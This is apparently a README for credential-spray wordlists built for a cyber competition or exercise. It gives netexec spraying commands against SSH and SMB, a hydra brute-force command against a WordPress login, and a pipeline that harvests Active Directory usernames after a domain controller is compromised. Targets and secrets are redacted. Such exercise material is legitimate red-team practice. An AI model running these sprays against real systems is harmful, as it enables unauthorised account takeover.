# Wordlists — Exercise Intelligence (Pattern A)

Credential spray lists for engagement use. Read CONFIDENCE notes before using.

## Files

### REDACTED
- **Theme:** REDACTED (REDACTED domain)
- **Confidence:** HIGH — based on quals PCAP analysis and environment reuse assumption
- **Top entry:** `REDACTED-SECRET` (CONFIRMED — scoring engine verified at quals)
- **Use only if:** quals topology verification passes (see REDACTED verification gate)
- **Fallback:** Bottom section contains universal exercise defaults that work regardless

### REDACTED
- **Confidence:** UNKNOWN for specific names; HIGH for format (FIRSTNAME_LASTNAME all caps)
- **Priority use:** Get real AD user list via `REDACTED` as soon as DC access is established, then spray that instead
- **Format:** Mix of service accounts (spray anytime) and format templates (replace with real roster)

## Usage examples

```bash
# Spray passwords against SSH hosts with known username
netexec ssh REDACTED-ADDR REDACTED-ADDR REDACTED-ADDR -u root -p REDACTED --no-bruteforce --continue-on-success

# Spray password list against SMB with known username
netexec smb <REDACTED> -u Administrator -p REDACTED --no-bruteforce --continue-on-success

# Spray username list against known password
netexec smb <dc-ip> -u REDACTED -p 'REDACTED-SECRET' --no-bruteforce --continue-on-success

# Hydra against WordPress
hydra -l admin -P REDACTED <REDACTED> http-post-form \
  "REDACTED:log=^USER^&pwd=REDACTED-SECRET" \
  -t 4 -f
```

## Updating during engagement

Once any DC access is established:
```bash
REDACTED -all REDACTED:'REDACTED-SECRET'REDACTED | \
  awk '{print $1}' > REDACTED
```
Use `REDACTED` instead of `REDACTED` for all subsequent sprays.
